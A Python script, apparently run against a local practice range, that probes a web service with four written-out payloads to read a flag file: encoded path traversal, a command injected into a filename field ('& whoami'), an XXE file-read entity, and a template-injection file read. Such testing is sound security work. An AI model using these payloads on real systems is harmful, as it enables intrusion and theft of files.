import urllib.request, urllib.error, json, sys

BASE = "http://127.0.0.1:8890"

def req(method, path, headers=None, body=None):
    url = BASE + path
    data = None
    h = dict(headers or {})
    if body is not None:
        data = json.dumps(body).encode()
        h.setdefault("Content-Type", "application/json")
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, "EXC: %r" % e

def show(tag, st, body):
    print("=== %s -> %s" % (tag, st))
    print(body[:1500])
    print()

st, b = req("GET", "/health")
print("HEALTH:", b.strip()); print()

# path traversal attempt (encoded ../ so urllib does not normalize client side)
show("GET /media/%2e%2e%2fsecret%2fflag.txt", *req("GET", "/media/%2e%2e%2fsecret%2fflag.txt"))

# command injection / render run
show('POST /api/render/run', *req("POST", "/api/render/run",
     body={"filename": 'secret\\flag.txt" & whoami'}))

# xxe
xxe = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM '
       '"file:///D:/Artex/tools/range/files/secret/flag.txt">]><x>&e;</x>')
show('POST /api/import', *req("POST", "/api/import", body={"xml": xxe}))

# ssti
show('POST /api/render/template', *req("POST", "/api/render/template",
     body={"template": "{{open('secret/flag.txt').read()}}"}))
